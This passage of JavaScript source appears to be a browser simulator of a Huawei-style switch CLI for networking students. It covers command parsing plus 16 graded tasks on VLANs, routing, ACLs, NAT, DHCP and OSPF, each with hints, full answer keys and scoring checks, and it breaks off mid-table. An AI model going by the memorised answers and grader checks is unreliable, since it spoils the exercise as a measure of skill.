        var nn = parseInt(tokens[2], 10);
        if (!D.acls[String(nn)]) { bad("Error: The ACL does not exist."); return; }
        f.nat = String(nn); return;
      }
      if (kw(t, "traffic-filter")) {
        if (!(kw(p, "inbound") || kw(p, "outbound"))) { bad(errWrong(p || t)); return; }
        if (!kw(p2, "acl")) { bad(errIncomplete("traffic-filter")); return; }
        var fa = parseInt(tokens[3], 10);
        if (!D.acls[String(fa)]) { bad("Error: The ACL does not exist."); return; }
        if (kw(p, "inbound")) f.filterIn = String(fa); else f.filterOut = String(fa);
        return;
      }
      if (kw(t, "undo")) return doUndo(tokens.slice(1), "iface", f);
      bad(errUnrec(t));
      return;
    }

    /* ---- ACL 视图 ---- */
    if (D.view === "acl") {
      var ac = D.acls[D.ctx];
      if (!ac) { enterView("system"); bad(errWrong(t)); return; }
      if (kw(t, "rule")) {
        var rn = parseInt(p, 10), ai = 2, act = "";
        if (rn) { act = tokens[2] || ""; ai = 3; } else { rn = (ac.rules.length + 1) * 5; act = p; ai = 2; }
        if (!(kw(act, "permit") || kw(act, "deny"))) { bad(errWrong(act || t)); return; }
        var rule = { id: rn, action: kw(act, "permit") ? "permit" : "deny", src: "", wild: "", any: false };
        var rest = tokens.slice(ai);
        if (kw(rest[0] || "", "source")) {
          if (kw(rest[1] || "", "any")) { rule.any = true; }
          else {
            if (ip2n(rest[1]) === null) { bad(errWrong(rest[1] || "source")); return; }
            rule.src = rest[1];
            rule.wild = rest[2] && ip2n(rest[2]) !== null ? rest[2] : "0.0.0.0";
          }
        }
        ac.rules = ac.rules.filter(function (r) { return r.id !== rn; });
        ac.rules.push(rule);
        ac.rules.sort(function (a, b) { return a.id - b.id; });
        return;
      }
      if (kw(t, "quit")) { enterView("system"); return; }
      if (kw(t, "display")) { out(showAcl(D.ctx)); return; }
      if (kw(t, "undo")) {
        var un = parseInt(tokens[2] || tokens[1] || "", 10);
        if (kw(t, "undo") && kw(p, "rule") && un) {
          ac.rules = ac.rules.filter(function (r) { return r.id !== un; });
          return;
        }
        bad(errUnrec("undo " + p)); return;
      }
      bad(errUnrec(t));
      return;
    }

    /* ---- OSPF 视图 ---- */
    if (D.view === "ospf") {
      if (!D.ospf) { enterView("system"); return; }
      if (kw(t, "router-id")) {
        if (ip2n(p) === null) { bad(errWrong(p || t)); return; }
        D.ospf.routerId = p; return;
      }
      if (kw(t, "area")) {
        var a = String(parseInt(p, 10));
        if (!/^\d+$/.test(a)) { bad(errWrong(p || t)); return; }
        D.ospf.areas[a] = D.ospf.areas[a] || { aid: a.indexOf(".") > -1 ? a : a + ".0.0.0", nets: [] };
        enterView("ospfarea", a);
        return;
      }
      if (kw(t, "quit")) { enterView("system"); return; }
      if (kw(t, "display")) { out(showOspf()); return; }
      bad(errUnrec(t));
      return;
    }

    /* ---- OSPF 区域视图 ---- */
    if (D.view === "ospfarea") {
      var area = D.ospf.areas[D.ctx];
      if (kw(t, "network")) {
        if (ip2n(p) === null) { bad(errWrong(p || t)); return; }
        var wild = tokens[2] && ip2n(tokens[2]) !== null ? tokens[2] : "0.0.0.0";
        var exists = area.nets.some(function (n) { return n.net === p && n.wild === wild; });
        if (!exists) area.nets.push({ net: p, wild: wild });
        return;
      }
      if (kw(t, "quit")) { enterView("ospf"); return; }
      if (kw(t, "display")) { out(showOspf()); return; }
      bad(errUnrec(t));
      return;
    }
  }

  function pad3(n) { n = String(n); while (n.length < 3) n = "0" + n; return n; }

  function doPort(f, tk) {
    var a = tk[0] || "", b = tk[1] || "", c = tk[2] || "", d = tk[3] || "";
    if (kw(a, "link-type")) {
      if (kw(b, "access")) { f.link = "access"; f.pvid = f.pvid || 1; f.allow = [f.pvid]; return; }
      if (kw(b, "trunk")) { f.link = "trunk"; f.allow = f.allow.length ? f.allow : [1]; f.pvid = f.pvid || 1; return; }
      if (kw(b, "hybrid")) { f.link = "hybrid"; return; }
      bad(errWrong(b || a)); return;
    }
    if (kw(a, "default") && kw(b, "vlan")) {
      var v = parseInt(c, 10);
      if (!(v >= 1 && v <= VLIMIT)) { bad(errWrong(c || b)); return; }
      if (!D.vlans[String(v)]) { bad("Error: The VLAN does not exist."); return; }
      if (f.link !== "access") { bad("Error: Please renew the default configurations."); return; }
      f.pvid = v; f.allow = [v]; return;
    }
    if (kw(a, "trunk")) {
      if (kw(b, "allow-pass") && kw(c, "vlan")) {
        if (f.link !== "trunk") { bad("Error: Please renew the default configurations."); return; }
        if (kw(d, "all")) { f.allow = []; for (var i = 1; i <= VLIMIT; i++) f.allow.push(i); return; }
        var list = [];
        tk.slice(3).forEach(function (x) {
          var mm = String(x).match(/^(\d+)(?:to(\d+))?$/i);
          if (!mm) return;
          var s = parseInt(mm[1], 10), e = mm[2] ? parseInt(mm[2], 10) : s;
          for (var k = s; k <= e && k <= VLIMIT; k++) if (f.allow.indexOf(k) < 0) list.push(k);
        });
        if (!list.length) { bad(errIncomplete("vlan")); return; }
        f.allow = f.allow.concat(list); return;
      }
      if (kw(b, "pvid") && kw(c, "vlan")) {
        var pv = parseInt(d, 10);
        if (!D.vlans[String(pv)]) { bad("Error: The VLAN does not exist."); return; }
        f.pvid = pv; return;
      }
    }
    bad(errUnrec(a || "port"));
  }

  function doUndo(tk, scope, f) {
    var a = tk[0] || "", b = tk[1] || "", c = tk[2] || "", d = tk[3] || "";
    if (scope === "iface") {
      if (kw(a, "shutdown")) { f.shut = false; return; }
      if (kw(a, "description")) { f.desc = ""; return; }
      if (kw(a, "ip") && kw(b, "address")) { f.ip = null; f.mask = 0; return; }
      if (kw(a, "port")) {
        var x = tk[1] || "", y = tk[2] || "", z = tk[3] || "";
        if (kw(x, "default")) { f.pvid = 1; f.allow = [1]; return; }
        if (kw(x, "trunk") && kw(y, "allow-pass")) {
          if (kw(z, "all")) { f.allow = [1]; return; }
          var rm = [];
          tk.slice(3).forEach(function (q) {
            var mm = String(q).match(/^(\d+)(?:to(\d+))?$/i);
            if (!mm) return;
            var s = parseInt(mm[1], 10), e = mm[2] ? parseInt(mm[2], 10) : s;
            for (var k = s; k <= e; k++) rm.push(k);
          });
          f.allow = f.allow.filter(function (v) { return rm.indexOf(v) < 0; });
          return;
        }
        if (kw(x, "link-type")) { f.link = "access"; f.pvid = 1; f.allow = [1]; return; }
      }
    }
    if (scope === "system") {
      if (kw(a, "vlan")) {
        var v = parseInt(b, 10);
        if (v === 1) { bad("Error: The VLAN 1 cannot be deleted."); return; }
        if (!D.vlans[String(v)]) { bad("Error: The VLAN does not exist."); return; }
        delete D.vlans[String(v)];
        Object.keys(D.ifs).forEach(function (k) {
          var g = D.ifs[k];
          if (g.kind === "eth" && g.pvid === v) { g.pvid = 1; g.allow = [1]; }
          if (g.kind === "eth" && g.link === "trunk") g.allow = g.allow.filter(function (x) { return x !== v; });
          if (g.kind === "vlanif" && g.vlan === v) delete D.ifs[k];
        });
        return;
      }
      if (kw(a, "interface")) {
        var nm = normIface(c ? b + c : b);
        if (nm && D.ifs[nm] && /^Vlanif/.test(nm)) { delete D.ifs[nm]; return; }
        bad(errWrong(b || a)); return;
      }
      if (kw(a, "ip") && kw(b, "route-static")) {
        var dst = tk[2], mask = tk[3], nh = tk[4];
        var keep = D.routes.filter(function (r) { return !(r.dst === dst && (mask ? r.mask === mask : true) && (nh ? r.nh === nh : true)); });
        D.routes = keep;
        return;
      }
    }
    bad(errUnrec(a || "undo"));
  }

  function doDisplay(tk) {
    var a = tk[0] || "", b = tk[1] || "";
    if (kw(a, "version")) { out(showVersion()); return; }
    if (kw(a, "current-configuration") || (kw(a, "current") && kw(b, "configuration"))) { out(showConfig()); return; }
    if (kw(a, "this")) { out(showThis()); return; }
    if (kw(a, "vlan")) { out(showVlan()); return; }
    if (kw(a, "acl")) {
      var ai = parseInt(tk[1], 10);
      if (ai) { out(showAcl(ai)); return; }
      var ids = Object.keys(D.acls);
      if (!ids.length) { out("Info: No ACL is configured."); return; }
      out(ids.map(function (i) { return showAcl(i); }).join("\n\n")); return;
    }
    if (kw(a, "ospf")) {
      if (kw(b, "peer") || kw(b, "brief")) { out(showOspfPeer()); return; }
      out(showOspf()); return;
    }
    if (kw(a, "eth-trunk")) { out(showEthTrunk()); return; }
    if (kw(a, "ip")) {
      if (kw(b, "routing-table")) { out(showRouting()); return; }
      if (kw(b, "interface")) { out(showIfBrief()); return; }
      if (kw(b, "pool")) { out(showIpPool()); return; }
      out(errUnrec("ip " + b)); return;
    }
    if (kw(a, "interface")) { out(showIfBrief()); return; }
    if (kw(a, "history")) { out((D.hist || []).map(function (h, i) { return padL(i + 1, 4) + "  " + h; }).join("\n") || ""); return; }
    bad(errUnrec(a || "display"));
  }

  /* OSPF 邻居：只在本机有 area network 且落在已配地址网段时，给一个 Full 邻居 */
  function wildToPrefix(w) {
    var n = ip2n(w);
    if (n === null) return 24;
    var ones = 0;
    for (var i = 0; i < 32; i++) if ((n >>> i) & 1) ones++;
    return 32 - ones;
  }
  function showOspfPeer() {
    if (!D.ospf) return "Info: The OSPF process is not running.";
    var nets = [];
    Object.keys(D.ospf.areas).forEach(function (a) {
      D.ospf.areas[a].nets.forEach(function (n) { nets.push({ aid: D.ospf.areas[a].aid, n: n.net, w: n.wild }); });
    });
    var L = ["OSPF Process " + D.ospf.pid + " with Router ID " + (D.ospf.routerId || "(auto)"),
      " Neighbors", "", " Area Id          Interface              Neighbor state"];
    var ips = allIPv4().filter(function (x) { return x.kind !== "sub"; });
    var shown = 0;
    nets.forEach(function (x) {
      if (shown >= 3) return;
      var ifn = "-";
      ips.forEach(function (y) {
        if (ifn === "-" && sameNet(y.ip, x.n, wildToPrefix(x.w))) ifn = y.n;
      });
      L.push(" " + padR(x.aid, 17) + padR(ifaceShort(ifn), 23) + "Full");
      shown++;
    });
    if (!shown) L.push(" (no neighbor)");
    return L.join("\n");
  }

  /* ---------------- 8 关任务 ---------------- */
  var TASKS = [
    {
      id: "t1", t: "改名 + 保存",
      brief: "把设备名从 <code>Huawei</code> 改成 <code>SW1</code>，再保存配置（<code>save</code> 后回 <code>y</code>）。",
      hint: "system-view 进系统视图，sysname SW1 改名，quit 回用户视图后 save。",
      answer: "system-view\nsysname SW1\nquit\nsave\ny",
      test: function () { return D.sysname === "SW1" && D.saved === true; }
    },
    {
      id: "t2", t: "批量建 VLAN 10 / 20",
      brief: "建 VLAN 10 与 VLAN 20（一条 <code>vlan batch</code> 更省事）。",
      hint: "系统视图下 vlan batch 10 20。",
      answer: "system-view\nvlan batch 10 20",
      test: function () { return !!D.vlans["10"] && !!D.vlans["20"]; }
    },
    {
      id: "t3", t: "Access 口划进 VLAN",
      brief: "GE0/0/1 设为 access 并划入 VLAN 10；GE0/0/2 设为 access 并划入 VLAN 20。",
      hint: "interface GigabitEthernet0/0/1 → port link-type access → port default vlan 10。",
      answer: "system-view\ninterface GigabitEthernet0/0/1\nport link-type access\nport default vlan 10\nquit\ninterface GigabitEthernet0/0/2\nport link-type access\nport default vlan 20",
      test: function () {
        var a = D.ifs["GigabitEthernet0/0/1"], b = D.ifs["GigabitEthernet0/0/2"];
        return a.link === "access" && a.pvid === 10 && !a.shut && b.link === "access" && b.pvid === 20 && !b.shut;
      }
    },
    {
      id: "t4", t: "Trunk 口放通 VLAN",
      brief: "GE0/0/3 设为 trunk，并放通 VLAN 10 和 VLAN 20（上联口用）。",
      hint: "port link-type trunk → port trunk allow-pass vlan 10 20。",
      answer: "system-view\ninterface GigabitEthernet0/0/3\nport link-type trunk\nport trunk allow-pass vlan 10 20",
      test: function () {
        var f = D.ifs["GigabitEthernet0/0/3"];
        return f.link === "trunk" && f.allow.indexOf(10) > -1 && f.allow.indexOf(20) > -1 && !f.shut;
      }
    },
    {
      id: "t5", t: "Vlanif 配网关地址",
      brief: "Vlanif10 配 <code>192.168.10.1/24</code>，Vlanif20 配 <code>192.168.20.1/24</code>，两个都得是 up。",
      hint: "interface Vlanif10 → ip address 192.168.10.1 24。Vlanif 要 up，先得有属于该 VLAN 的端口 up。",
      answer: "system-view\ninterface Vlanif10\nip address 192.168.10.1 255.255.255.0\nquit\ninterface Vlanif20\nip address 192.168.20.1 255.255.255.0",
      test: function () {
        var a = D.ifs["Vlanif10"], b = D.ifs["Vlanif20"];
        return !!a && !!b && a.ip === "192.168.10.1" && a.mask === 24 && vlanifUp("Vlanif10") &&
          b.ip === "192.168.20.1" && b.mask === 24 && vlanifUp("Vlanif20");
      }
    },
    {
      id: "t6", t: "默认路由",
      brief: "加一条默认路由，下一跳 <code>192.168.10.254</code>。加完 <code>display ip routing-table</code> 看一眼。",
      hint: "ip route-static 0.0.0.0 0.0.0.0 192.168.10.254。",
      answer: "system-view\nip route-static 0.0.0.0 0.0.0.0 192.168.10.254\ndisplay ip routing-table",
      test: function () {
        return D.routes.some(function (r) { return r.dst === "0.0.0.0" && r.mask === "0.0.0.0" && r.nh === "192.168.10.254"; });
      }
    },
    {
      id: "t7", t: "明细路由 + 接口描述",
      brief: "加明细路由 <code>172.16.0.0/16</code> 下一跳 <code>192.168.20.254</code>；再给 GE0/0/4 加描述 <code>to-PC</code>。",
      hint: "ip route-static 172.16.0.0 255.255.0.0 192.168.20.254；接口视图 description to-PC。",
      answer: "system-view\nip route-static 172.16.0.0 255.255.0.0 192.168.20.254\ninterface GigabitEthernet0/0/4\ndescription to-PC",
      test: function () {
        var okR = D.routes.some(function (r) { return r.dst === "172.16.0.0" && r.mask === "255.255.0.0" && r.nh === "192.168.20.254"; });
        return okR && D.ifs["GigabitEthernet0/0/4"].desc === "to-PC";
      }
    },
    {
      id: "t8", t: "综合：加一个 VLAN 全链路",
      brief: "新建 VLAN 30；GE0/0/4 划入 VLAN 30（access）；GE0/0/3 的 trunk 再放通 30；Vlanif30 配 <code>192.168.30.1/24</code>；加路由 <code>10.0.0.0/8</code> 下一跳 <code>192.168.30.254</code>。",
      hint: "一关串起建 VLAN、接入口、trunk、三层接口、静态路由五件事。",
      answer: "system-view\nvlan batch 30\ninterface GigabitEthernet0/0/4\nport link-type access\nport default vlan 30\nquit\ninterface GigabitEthernet0/0/3\nport trunk allow-pass vlan 30\nquit\ninterface Vlanif30\nip address 192.168.30.1 255.255.255.0\nquit\nip route-static 10.0.0.0 255.0.0.0 192.168.30.254",
      test: function () {
        var f4 = D.ifs["GigabitEthernet0/0/4"], f3 = D.ifs["GigabitEthernet0/0/3"], v30 = D.ifs["Vlanif30"];
        return !!D.vlans["30"] && f4.link === "access" && f4.pvid === 30 &&
          f3.allow.indexOf(30) > -1 && !!v30 && v30.ip === "192.168.30.1" && v30.mask === 24 && vlanifUp("Vlanif30") &&
          D.routes.some(function (r) { return r.dst === "10.0.0.0" && r.mask === "255.0.0.0" && r.nh === "192.168.30.254"; });
      }
    },
    {
      id: "t9", t: "链路聚合 Eth-Trunk",
      brief: "建 <code>Eth-Trunk1</code>（<code>mode lacp</code>），把 GE0/0/1、GE0/0/2 加进去；Eth-Trunk1 设 trunk 并放通 VLAN 10 20。",
      hint: "interface Eth-Trunk1 → mode lacp → port link-type trunk → port trunk allow-pass vlan 10 20；再进 GE0/0/1、GE0/0/2 各打 eth-trunk 1。",
      answer: "system-view\ninterface Eth-Trunk1\nmode lacp\nport link-type trunk\nport trunk allow-pass vlan 10 20\nquit\ninterface GigabitEthernet0/0/1\neth-trunk 1\nquit\ninterface GigabitEthernet0/0/2\neth-trunk 1",
      test: function () {
        var t = D.ifs["Eth-Trunk1"], a = D.ifs["GigabitEthernet0/0/1"], b = D.ifs["GigabitEthernet0/0/2"];
        return !!t && t.mode === "lacp" && t.link === "trunk" && t.allow.indexOf(10) > -1 && t.allow.indexOf(20) > -1 &&
          a.ethTrunk === "Eth-Trunk1" && b.ethTrunk === "Eth-Trunk1";
      }
    },
    {
      id: "t10", t: "单臂路由（子接口）",
      brief: "GE0/0/1.10 子接口：<code>dot1q termination vid 10</code>，地址 <code>192.168.10.254/24</code>，并开 <code>arp broadcast enable</code>。",
      hint: "interface GigabitEthernet0/0/1.10 → dot1q termination vid 10 → ip address 192.168.10.254 24 → arp broadcast enable。",
      answer: "system-view\ninterface GigabitEthernet0/0/1.10\ndot1q termination vid 10\nip address 192.168.10.254 255.255.255.0\narp broadcast enable",
      test: function () {
        var s = D.ifs["GigabitEthernet0/0/1.10"];
        return !!s && s.dot1q === 10 && s.ip === "192.168.10.254" && s.mask === 24 && s.arp === true;
      }
    },
    {
      id: "t11", t: "浮动静态路由",
      brief: "两条默认路由：主用下一跳 <code>192.168.10.254</code>（默认优先级 60），备用下一跳 <code>192.168.20.254</code> 加 <code>preference 70</code>。",
      hint: "ip route-static 0.0.0.0 0.0.0.0 192.168.20.254 preference 70。display ip routing-table 里 Pre 列能看到 60 和 70。",
      answer: "system-view\nip route-static 0.0.0.0 0.0.0.0 192.168.10.254\nip route-static 0.0.0.0 0.0.0.0 192.168.20.254 preference 70",
      test: function () {
        var d = D.routes.filter(function (r) { return r.dst === "0.0.0.0" && r.mask === "0.0.0.0"; });
        var main = d.some(function (r) { return r.nh === "192.168.10.254" && (r.pref || 60) === 60; });
        var back = d.some(function (r) { return r.nh === "192.168.20.254" && r.pref === 70; });
        return main && back;
      }
    },
    {
      id: "t12", t: "DHCP 接口地址池",
      brief: "<code>dhcp enable</code> 后，Vlanif10 用 <code>dhcp select interface</code>，DNS 给 <code>114.114.114.114</code> 和 <code>8.8.8.8</code>。",
      hint: "系统视图 dhcp enable；interface Vlanif10 → dhcp select interface → dhcp server dns-list 114.114.114.114 8.8.8.8。",
      answer: "system-view\ndhcp enable\ninterface Vlanif10\ndhcp select interface\ndhcp server dns-list 114.114.114.114 8.8.8.8",
      test: function () {
        var p = D.dhcp && D.dhcp.pools ? D.dhcp.pools["Vlanif10"] : null;
        return !!(D.dhcp && D.dhcp.enable && p && p.select === "interface" &&
          p.dns.indexOf("114.114.114.114") > -1 && p.dns.indexOf("8.8.8.8") > -1);
      }
    },
    {
      id: "t13", t: "ACL 限制网段",
      brief: "建基本 ACL <code>2000</code>：rule 5 拒绝 <code>192.168.10.0/24</code>，rule 10 放通所有；在 GE0/0/3 入方向应用。",
      hint: "acl number 2000（进 ACL 视图）→ rule 5 deny source 192.168.10.0 0.0.0.255 → rule 10 permit → quit；interface GigabitEthernet0/0/3 → traffic-filter inbound acl 2000。",
      answer: "system-view\nacl number 2000\nrule 5 deny source 192.168.10.0 0.0.0.255\nrule 10 permit\nquit\ninterface GigabitEthernet0/0/3\ntraffic-filter inbound acl 2000",
      test: function () {
        var ac = D.acls["2000"], f = D.ifs["GigabitEthernet0/0/3"];
        if (!ac || !f || f.filterIn !== "2000") return false;
        var deny = ac.rules.some(function (r) { return r.action === "deny" && r.src === "192.168.10.0" && r.wild === "0.0.0.255"; });
        var allow = ac.rules.some(function (r) { return r.action === "permit" && (r.any || !r.src); });
        return deny && allow;
      }
    },
    {
      id: "t14", t: "NAT Easy-IP",
      brief: "ACL <code>2001</code> 放通 <code>192.168.10.0/24</code>；GE0/0/4 上 <code>nat outbound 2001</code>（出接口地址转换）。",
      hint: "acl number 2001 → rule 5 permit source 192.168.10.0 0.0.0.255 → quit；interface GigabitEthernet0/0/4 → nat outbound 2001。",
      answer: "system-view\nacl number 2001\nrule 5 permit source 192.168.10.0 0.0.0.255\nquit\ninterface GigabitEthernet0/0/4\nnat outbound 2001",
      test: function () {
        var ac = D.acls["2001"], f = D.ifs["GigabitEthernet0/0/4"];
        if (!ac || !f || f.nat !== "2001") return false;
        return ac.rules.some(function (r) { return r.action === "permit" && r.src === "192.168.10.0" && r.wild === "0.0.0.255"; });
      }
    },
    {
      id: "t15", t: "OSPF 单区域",
      brief: "<code>ospf 1 router-id 1.1.1.1</code>，area 0 里宣告 <code>192.168.10.0/24</code> 和 <code>192.168.20.0/24</code>。",
      hint: "ospf 1 router-id 1.1.1.1 → area 0 → network 192.168.10.0 0.0.0.255 → network 192.168.20.0 0.0.0.255。",
      answer: "system-view\nospf 1 router-id 1.1.1.1\narea 0\nnetwork 192.168.10.0 0.0.0.255\nnetwork 192.168.20.0 0.0.0.255",
      test: function () {
        var o = D.ospf;
        if (!o || o.routerId !== "1.1.1.1" || !o.areas["0"]) return false;
        var n = o.areas["0"].nets;
        return n.some(function (x) { return x.net === "192.168.10.0" && x.wild === "0.0.0.255"; }) &&
          n.some(function (x) { return x.net === "192.168.20.0" && x.wild === "0.0.0.255"; });
      }
    },
    {
      id: "t16", t: "综合：新 VLAN 接进聚合口与 OSPF",
      brief: "建 VLAN 40；GE0/0/4 划入 VLAN 40（access）；Eth-Trunk1 放通 40；Vlanif40 配 <code>192.168.40.1/24</code> 并开接口 DHCP；OSPF area 0 宣告 <code>192.168.40.0 0.0.0.255</code>。",
      hint: "一条链串五件事：vlan batch 40 → access 口 → trunk 放通 → Vlanif40 地址 + dhcp select interface → ospf area 0 network。",
      answer: "system-view\nvlan batch 40\ninterface GigabitEthernet0/0/4\nport link-type access\nport default vlan 40\nquit\ninterface Eth-Trunk1\nport trunk allow-pass vlan 40\nquit\ninterface Vlanif40\nip address 192.168.40.1 255.255.255.0\ndhcp select interface\nquit\nospf 1\narea 0\nnetwork 192.168.40.0 0.0.0.255",
      test: function () {
        var f4 = D.ifs["GigabitEthernet0/0/4"], t = D.ifs["Eth-Trunk1"], v40 = D.ifs["Vlanif40"];
        var pool = D.dhcp && D.dhcp.pools ? D.dhcp.pools["Vlanif40"] : null;
        var ospfOk = D.ospf && D.ospf.areas["0"] && D.ospf.areas["0"].nets.some(function (x) {
          return x.net === "192.168.40.0" && x.wild === "0.0.0.255";
        });
        return !!D.vlans["40"] && f4.link === "access" && f4.pvid === 40 && !!t && t.allow.indexOf(40) > -1 &&
          !!v40 && v40.ip === "192.168.40.1" && v40.mask === 24 && vlanifUp("Vlanif40") && !!pool && !!ospfOk;
      }
    }
  ];

  /* --------------------------------------------------------------------------
     判分点：照国家虚拟仿真平台那套「步骤赋分表」拆——一关不是一个“过/不过”，
     是几个判分点各给分，缺哪个点一眼看清。满分统一 10 分。
     -------------------------------------------------------------------------- */
  function hasRoute(dst, mask, nh) {
    return D.routes.some(function (r) { return r.dst === dst && r.mask === mask && (!nh || r.nh === nh); });
  }
  var PTS = {
    t1: [
      { n: "sysname 改成 SW1", w: 6, f: function () { return D.sysname === "SW1"; } },
      { n: "配置已写进存储（save → y）", w: 4, f: function () { return D.saved === true; } }
    ],
    t2: [
      { n: "VLAN 10 建出来了", w: 5, f: function () { return !!D.vlans["10"]; } },
      { n: "VLAN 20 建出来了", w: 5, f: function () { return !!D.vlans["20"]; } }
    ],
    t3: [
      { n: "GE0/0/1 是 access", w: 2, f: function () { return D.ifs["GigabitEthernet0/0/1"].link === "access"; } },
      { n: "GE0/0/1 默认 VLAN 10", w: 3, f: function () { return D.ifs["GigabitEthernet0/0/1"].pvid === 10; } },
      { n: "GE0/0/2 是 access", w: 2, f: function () { return D.ifs["GigabitEthernet0/0/2"].link === "access"; } },
      { n: "GE0/0/2 默认 VLAN 20", w: 3, f: function () { return D.ifs["GigabitEthernet0/0/2"].pvid === 20; } }
    ],
    t4: [
      { n: "GE0/0/3 改成 trunk", w: 4, f: function () { return D.ifs["GigabitEthernet0/0/3"].link === "trunk"; } },
      { n: "trunk 放通 VLAN 10", w: 3, f: function () { return D.ifs["GigabitEthernet0/0/3"].allow.indexOf(10) > -1; } },
      { n: "trunk 放通 VLAN 20", w: 3, f: function () { return D.ifs["GigabitEthernet0/0/3"].allow.indexOf(20) > -1; } }
    ],
    t5: [
      { n: "Vlanif10 地址 192.168.10.1/24", w: 3, f: function () { var a = D.ifs["Vlanif10"]; return !!a && a.ip === "192.168.10.1" && a.mask === 24; } },
      { n: "Vlanif10 状态 up", w: 2, f: function () { return vlanifUp("Vlanif10"); } },
      { n: "Vlanif20 地址 192.168.20.1/24", w: 3, f: function () { var b = D.ifs["Vlanif20"]; return !!b && b.ip === "192.168.20.1" && b.mask === 24; } },
      { n: "Vlanif20 状态 up", w: 2, f: function () { return vlanifUp("Vlanif20"); } }
    ],
    t6: [
      { n: "有一条 0.0.0.0/0 默认路由", w: 5, f: function () { return hasRoute("0.0.0.0", "0.0.0.0"); } },
      { n: "下一跳是 192.168.10.254", w: 5, f: function () { return hasRoute("0.0.0.0", "0.0.0.0", "192.168.10.254"); } }
    ],
    t7: [
      { n: "明细路由 172.16.0.0/16", w: 3, f: function () { return hasRoute("172.16.0.0", "255.255.0.0"); } },
      { n: "下一跳 192.168.20.254", w: 3, f: function () { return hasRoute("172.16.0.0", "255.255.0.0", "192.168.20.254"); } },
      { n: "GE0/0/4 描述 to-PC", w: 4, f: function () { return D.ifs["GigabitEthernet0/0/4"].desc === "to-PC"; } }
    ],
    t8: [
      { n: "VLAN 30 建出来", w: 1, f: function () { return !!D.vlans["30"]; } },
      { n: "GE0/0/4 划进 VLAN 30", w: 3, f: function () { var f = D.ifs["GigabitEthernet0/0/4"]; return f.link === "access" && f.pvid === 30; } },
      { n: "trunk 放通 VLAN 30", w: 2, f: function () { return D.ifs["GigabitEthernet0/0/3"].allow.indexOf(30) > -1; } },
      { n: "Vlanif30 地址并对上", w: 2, f: function () { var v = D.ifs["Vlanif30"]; return !!v && v.ip === "192.168.30.1" && v.mask === 24 && vlanifUp("Vlanif30"); } },
      { n: "路由 10.0.0.0/8 指向 192.168.30.254", w: 2, f: function () { return hasRoute("10.0.0.0", "255.0.0.0", "192.168.30.254"); } }
    ],
    t9: [
      { n: "Eth-Trunk1 建出来", w: 1, f: function () { return !!D.ifs["Eth-Trunk1"]; } },
      { n: "工作模式 lacp", w: 2, f: function () { var t = D.ifs["Eth-Trunk1"]; return !!t && t.mode === "lacp"; } },
      { n: "成员口 GE0/0/1 加进聚合", w: 2, f: function () { return D.ifs["GigabitEthernet0/0/1"].ethTrunk === "Eth-Trunk1"; } },
      { n: "成员口 GE0/0/2 加进聚合", w: 2, f: function () { return D.ifs["GigabitEthernet0/0/2"].ethTrunk === "Eth-Trunk1"; } },
      { n: "聚合口 trunk 放通 10 / 20", w: 3, f: function () { var t = D.ifs["Eth-Trunk1"]; return !!t && t.link === "trunk" && t.allow.indexOf(10) > -1 && t.allow.indexOf(20) > -1; } }
    ],
    t10: [
      { n: "子接口 GE0/0/1.10 存在", w: 2, f: function () { return !!D.ifs["GigabitEthernet0/0/1.10"]; } },
      { n: "dot1q 终结 VLAN 10", w: 3, f: function () { var s = D.ifs["GigabitEthernet0/0/1.10"]; return !!s && s.dot1q === 10; } },
      { n: "地址 192.168.10.254/24", w: 3, f: function () { var s = D.ifs["GigabitEthernet0/0/1.10"]; return !!s && s.ip === "192.168.10.254" && s.mask === 24; } },
      { n: "arp broadcast enable", w: 2, f: function () { var s = D.ifs["GigabitEthernet0/0/1.10"]; return !!s && s.arp === true; } }
    ],
    t11: [
      { n: "主用默认路由（优先级 60）", w: 5, f: function () { return D.routes.some(function (r) { return r.dst === "0.0.0.0" && r.mask === "0.0.0.0" && r.nh === "192.168.10.254" && (r.pref || 60) === 60; }); } },
      { n: "备用默认路由 preference 70", w: 5, f: function () { return D.routes.some(function (r) { return r.dst === "0.0.0.0" && r.mask === "0.0.0.0" && r.nh === "192.168.20.254" && r.pref === 70; }); } }
    ],
    t12: [
      { n: "全局 dhcp enable", w: 2, f: function () { return !!(D.dhcp && D.dhcp.enable); } },
      { n: "Vlanif10 用接口地址池", w: 4, f: function () { var p = D.dhcp && D.dhcp.pools && D.dhcp.pools["Vlanif10"]; return !!p && p.select === "interface"; } },
      { n: "DNS 114.114.114.114", w: 2, f: function () { var p = D.dhcp && D.dhcp.pools && D.dhcp.pools["Vlanif10"]; return !!p && (p.dns || []).indexOf("114.114.114.114") > -1; } },
      { n: "DNS 8.8.8.8", w: 2, f: function () { var p = D.dhcp && D.dhcp.pools && D.dhcp.pools["Vlanif10"]; return !!p && (p.dns || []).indexOf("8.8.8.8") > -1; } }
    ],
    t13: [
      { n: "基本 ACL 2000 建出来", w: 2, f: function () { return !!D.acls["2000"]; } },
      { n: "rule 5 拒绝 192.168.10.0/24", w: 3, f: function () { var a = D.acls["2000"]; return !!a && a.rules.some(function (r) { return r.action === "deny" && r.src === "192.168.10.0" && r.wild === "0.0.0.255"; }); } },
      { n: "rule 10 放通其余", w: 3, f: function () { var a = D.acls["2000"]; return !!a && a.rules.some(function (r) { return r.action === "permit" && (r.any || !r.src); }); } },
      { n: "在 GE0/0/3 入方向应用", w: 2, f: function () { return D.ifs["GigabitEthernet0/0/3"].filterIn === "2000"; } }
    ],
    t14: [
      { n: "ACL 2001 建出来", w: 2, f: function () { return !!D.acls["2001"]; } },
      { n: "放通 192.168.10.0/24", w: 3, f: function () { var a = D.acls["2001"]; return !!a && a.rules.some(function (r) { return r.action === "permit" && r.src === "192.168.10.0" && r.wild === "0.0.0.255"; }); } },
      { n: "GE0/0/4 nat outbound 2001", w: 5, f: function () { return D.ifs["GigabitEthernet0/0/4"].nat === "2001"; } }
    ],
    t15: [
      { n: "router-id 1.1.1.1", w: 3, f: function () { return !!(D.ospf && D.ospf.routerId === "1.1.1.1"); } },
      { n: "area 0 建出来", w: 2, f: function () { return !!(D.ospf && D.ospf.areas && D.ospf.areas["0"]); } },
      { n: "宣告 192.168.10.0/24", w: 2.5, f: function () { return !!(D.ospf && D.ospf.areas && D.ospf.areas["0"] && D.ospf.areas["0"].nets.some(function (x) { return x.net === "192.168.10.0" && x.wild === "0.0.0.255"; })); } },
      { n: "宣告 192.168.20.0/24", w: 2.5, f: function () { return !!(D.ospf && D.ospf.areas && D.ospf.areas["0"] && D.ospf.areas["0"].nets.some(function (x) { return x.net === "192.168.20.0" && x.wild === "0.0.0.255"; })); } }
    ],
    t16: [
